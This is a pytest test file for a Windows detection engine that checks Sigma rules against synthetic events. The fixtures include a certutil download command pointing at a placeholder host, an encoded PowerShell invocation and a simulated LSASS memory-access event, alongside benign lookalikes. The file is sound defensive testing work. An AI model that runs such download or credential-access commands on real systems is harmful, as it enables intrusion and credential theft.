from pathlib import Path

import pytest

from app.ingestion.normalization import normalize_event
from app.models.detection import Batch
from app.rules.sigma_loader import (
    SigmaRuleError,
    compile_sigma_rule,
    load_sigma_rules,
)
from app.services import detection_engine


@pytest.fixture(autouse=True)
def clear_correlation_state():
    detection_engine._hits.clear()
    detection_engine._windows_logon_failures.clear()
    detection_engine._sigma_hits.clear()
    yield
    detection_engine._hits.clear()
    detection_engine._windows_logon_failures.clear()
    detection_engine._sigma_hits.clear()


def _analyze(monkeypatch, record, hostname="workstation-01"):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *args: False)
    record.setdefault("synthetic", True)
    event = normalize_event(record)
    batch = Batch(agent_id="endpoint-01", hostname=hostname, events=[event])
    return detection_engine.analyze(batch, batch.events[0]), saved


def _process_event(image, command_line, *, parent_image=r"C:\Windows\explorer.exe"):
    return {
        "EventID": 4688,
        "Channel": "Security",
        "timestamp": 1_800_000_000,
        "EventData": {
            "NewProcessName": image,
            "CommandLine": command_line,
            "ParentProcessName": parent_image,
            "SubjectUserName": "LAB\\analyst",
        },
        "Message": "A new process has been created.",
    }


def test_curated_sigma_rules_load_and_replace_migrated_rule_ids():
    rules = load_sigma_rules()
    rules_by_id = {rule["id"]: rule for rule in rules}

    assert {4101, 4201, 4202, 4301, 4302, 4303, 4304, 4305, 4306} <= set(
        rules_by_id
    )
    assert len(rules) == len(rules_by_id)
    assert rules_by_id[4101]["metadata"]["mitre"]["id"] == "T1204.002"
    assert rules_by_id[4201]["metadata"]["mitre"]["id"] == "T1136.001"
    assert rules_by_id[4301]["metadata"]["required_fields"] == [
        "EventID",
        "Image",
        "CommandLine",
        "User",
    ]


def test_encoded_powershell_alerts_and_approved_admin_powershell_lookalike_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -EncodedCommand QUJDRA==",
        ),
    )
    assert count == 1
    assert saved[0][3:6] == (4301, 10, "Encoded or hidden PowerShell process")
    assert "CommandLine=powershell.exe -EncodedCommand QUJDRA==" in saved[0][7]
    assert "MITRE=T1059.001" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -File C:\\Admin\\maintenance.ps1",
        ),
    )
    assert count == 0
    assert saved == []


def test_lolbin_matching_requires_expected_image_and_arguments(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -split -f https://example.invalid/file",
        ),
    )
    assert count == 1
    assert saved[0][3] == 4302
    assert "Image=C:\\Windows\\System32\\certutil.exe" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -hashfile C:\\Program Files\\app\\installer.exe SHA256",
        ),
    )
    assert count == 0
    assert saved == []


def test_office_updater_and_unusual_word_in_non_office_command_are_benign(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Program Files\Microsoft Office\root\Office16\OfficeClickToRun.exe",
            "OfficeClickToRun.exe /update",
            parent_image=(
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
            ),
        ),
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\notepad.exe",
            "notepad.exe C:\\Lab\\powershell-notes.txt",
        ),
    )
    assert count == 0
    assert saved == []


def test_lsass_process_access_requires_target_and_selected_access_mask(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 10,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "timestamp": 1_800_000_000,
            "EventData": {
                "SourceImage": r"C:\Program Files\Lab\inspector.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1010",
                "CallTrace": "sampled trace",
                "User": "LAB\\analyst",
            },
            "Message": "Process accessed.",
        },
    )
    assert count == 1
    assert saved[0][3] == 4303
    assert "TargetImage=C:\\Windows\\System32\\lsass.exe" in saved[0][7]
    assert "GrantedAccess=0x1010" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 10,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "SourceImage": r"C:\Program Files\Security\scanner.exe",
                "TargetImage": r"C:\Windows\System32\notepad.exe",
                "GrantedAccess": "0x1010",
            },
            "Message": "Process accessed.",
        },
    )
    assert count == 0
    assert saved == []


@pytest.mark.parametrize(
    ("event_id", "channel", "event_data", "rule_id"),
    [
        ("7045", "System", {"ServiceName": "LabAgent"}, 4304),
        ("4698", "Security", {"TaskName": "\\Lab\\Maintenance"}, 4305),
        ("1102", "Security", {"SubjectUserName": "LAB\\admin"}, 4306),
    ],
)
def test_persistence_and_log_clear_events_alert_with_structured_evidence(
    monkeypatch, event_id, channel, event_data, rule_id
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": channel,
            "timestamp": 1_800_000_000,
            "EventData": event_data,
            "Message": "Sanitized Windows event.",
        },
    )
    assert count == 1
    assert saved[0][3] == rule_id
    assert f"EventID={event_id}" in saved[0][7]
    assert f"Channel={channel}" in saved[0][7]


@pytest.mark.parametrize(
    ("event_id", "channel", "event_data"),
    [
        (4722, "Security", {"TargetUserName": "lab-user"}),
        (7046, "System", {"ServiceName": "LabAgent"}),
        (4702, "Security", {"TaskName": "\\Lab\\Maintenance"}),
        (1101, "Security", {"SubjectUserName": "LAB\\admin"}),
    ],
)
def test_account_persistence_and_audit_rules_reject_other_event_ids(
    monkeypatch, event_id, channel, event_data
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": channel,
            "EventData": event_data,
            "Message": "Sanitized nearby Windows event.",
        },
    )

    assert count == 0
    assert saved == []


def test_benign_installer_service_event_is_reported_as_reviewable_change(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 7045,
            "Channel": "System",
            "EventData": {
                "ServiceName": "ApprovedUpdater",
                "ImagePath": r"C:\Program Files\Vendor\updater-service.exe",
                "AccountName": "LocalSystem",
            },
            "Message": "A service was installed by approved software.",
        },
    )

    # Rule 4304 flags a service installation, not maliciousness; benign installs
    # remain reviewable alerts until allowlisting/tuning is implemented.
    assert count == 1
    assert saved[0][3] == 4304


def test_sigma_count_correlation_uses_field_host_and_time_window(monkeypatch):
    definition = {
        "title": "Repeated failed logons",
        "rule_id": 9901,
        "description": "Test correlation rule.",
        "level": "medium",
        "logsource": {
            "product": "windows",
            "service": "security",
            "category": "authentication",
        },
        "detection": {
            "selection": {"EventID": "4625"},
            "condition": "selection",
        },
        "correlation": {"field": "IpAddress", "count": 2, "timeframe": "60s"},
        "mitre": {"id": "T1110.001", "name": "Password Guessing"},
        "required_fields": ["EventID", "IpAddress", "TargetUserName", "LogonType"],
        "severity_rationale": "Review repeated failures.",
        "benign_explanations": ["Mistyped passwords."],
        "tuning": ["Set threshold from baseline."],
    }
    test_rule = compile_sigma_rule(definition, Path("correlation-test.yml"))
    monkeypatch.setattr(detection_engine, "RULES", [test_rule])

    first, first_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "IpAddress": "192.0.2.55",
                "TargetUserName": "lab-user",
                "LogonType": "3",
            },
            "Message": "Logon failure.",
        },
    )
    count, alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_010,
            "synthetic": False,
            "EventData": {"IpAddress": "192.0.2.55"},
            "Message": "Operational event must not join synthetic state.",
        },
    )
    assert count == 0
    assert alerts == []

    count, alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_020,
            "EventData": {"IpAddress": "192.0.2.55"},
            "Message": "Different host must not join correlation state.",
        },
        hostname="workstation-02",
    )
    assert count == 0
    assert alerts == []

    second, second_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_030,
            "EventData": {
                "IpAddress": "192.0.2.55",
                "TargetUserName": "lab-user",
                "LogonType": "3",
            },
            "Message": "Logon failure.",
        },
    )

    assert first == 0
    assert first_alerts == []
    assert second == 1
    assert second_alerts[0][3] == 9901
    assert "CorrelationField=IpAddress" in second_alerts[0][7]
    assert "CorrelationValue=192.0.2.55" in second_alerts[0][7]
    assert "Count=2" in second_alerts[0][7]


def test_sigma_subset_rejects_unsupported_condition_syntax():
    definition = {
        "title": "Unsupported condition",
        "rule_id": 9902,
        "description": "Test invalid construct.",
        "level": "low",
        "logsource": {
            "product": "windows",
            "service": "security",
            "category": "authentication",
        },
        "detection": {
            "selection": {"EventID": "4625"},
            "condition": "1 of selection*",
        },
        "mitre": {"id": "T1110.001", "name": "Password Guessing"},
        "required_fields": ["EventID"],
        "severity_rationale": "Test.",
        "benign_explanations": ["Test."],
        "tuning": ["Test."],
    }

    with pytest.raises(SigmaRuleError, match="unsupported condition syntax"):
        compile_sigma_rule(definition, Path("unsupported.yml"))


def test_missing_sigma_directory_fails_explicitly(tmp_path):
    with pytest.raises(SigmaRuleError, match="directory does not exist"):
        load_sigma_rules(tmp_path / "missing")
